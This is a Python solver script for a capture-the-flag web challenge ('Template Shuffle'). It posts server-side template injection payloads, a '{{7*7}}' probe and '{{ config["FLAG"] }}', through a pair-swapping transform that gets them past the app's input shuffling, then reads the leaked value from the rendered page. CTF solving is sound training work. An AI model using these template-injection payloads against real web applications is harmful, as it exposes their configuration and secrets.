#!/usr/bin/env python3
"""Template Shuffle — solver.
Usage: python solve.py [http://host:5000]
"""
import re
import sys
import urllib.parse
import urllib.request

URL = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:5000"


def shuffl3(text: str) -> str:
    """Swapping adjacent pairs is its own inverse: applying it twice restores the input."""
    chars = list(text)
    for i in range(0, len(chars) - 1, 2):
        chars[i], chars[i + 1] = chars[i + 1], chars[i]
    return "".join(chars)


def send(payload: str) -> str:
    data = urllib.parse.urlencode({"name": shuffl3(payload), "occasion": "Happy Birthday!"}).encode()
    with urllib.request.urlopen(URL, data=data, timeout=10) as r:
        html = r.read().decode()
    m = re.search(r'<div class="to">Dear (.*?),</div>', html, re.S)
    return m.group(1) if m else html


print("[*] Probe  {{7*7}}             ->", send("{{7*7}}"))
print("[*] Sent as", repr(shuffl3('{{ config["FLAG"] }}')))
out = send('{{ config["FLAG"] }}')
# Print the full rendered value: dynamic-flag tail mode appends a per-team
# suffix, so don't clip at the first closing brace.
print("[+] Flag:", out.strip())
